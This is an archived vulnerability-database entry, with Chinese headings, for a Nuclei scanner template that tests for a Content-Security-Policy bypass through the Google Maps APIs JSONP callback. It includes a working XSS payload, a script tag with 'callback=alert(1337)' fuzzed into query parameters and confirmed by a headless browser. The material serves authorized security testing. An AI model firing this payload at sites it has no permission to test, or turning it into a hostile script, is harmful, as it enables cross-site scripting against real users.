---
title: 'google-maps-apis-csp-bypass: Content-Security-Policy Bypass - Google Maps APIs'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Maps APIs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-apis-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/wostC_-tCf89R9skhs4hjOF1F12mrjIC4yijE9iOc_Xg0CpuxeqdUeQWx4PfAJ2cubVLViOQIJBNNVMrGX7VwaxHofM-Y6LyzZna1-j-Ixn030L_hzzdpOjmEsOR7wQ
references:
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://content-security-policy.com/examples/google-maps/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
---

# google-maps-apis-csp-bypass: Content-Security-Policy Bypass - Google Maps APIs

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wostC_-tCf89R9skhs4hjOF1F12mrjIC4yijE9iOc_Xg0CpuxeqdUeQWx4PfAJ2cubVLViOQIJBNNVMrGX7VwaxHofM-Y6LyzZna1-j-Ixn030L_hzzdpOjmEsOR7wQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Maps APIs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-maps-apis-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Maps APIs
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-maps-apis,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_maps_apis_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://maps.googleapis.com/maps/api/js?callback=alert(1337)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_maps_apis_csp_xss == true"
# digest: 4a0a0047304502205f55a9f6db290888649a14886a0662a6ed5dcac2d851d1246be8fa5d37f825e2022100c79cebdd1127ed8f84ad01e41162437766deeecca6faa114827aeec44c72be1b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-maps-apis-csp-bypass-content-security-policy-bypass-google-maps-apis.yaml`](../../pocs/2025/2025_google-maps-apis-csp-bypass-content-security-policy-bypass-google-maps-apis.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-maps-apis-csp-bypass.yaml
- https://developers.google.com/maps/documentation/javascript/content-security-policy
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://blog.criticalthinkingpodcast.io/p/nahamcon-csp-bypasses
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://content-security-policy.com/examples/google-maps/
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
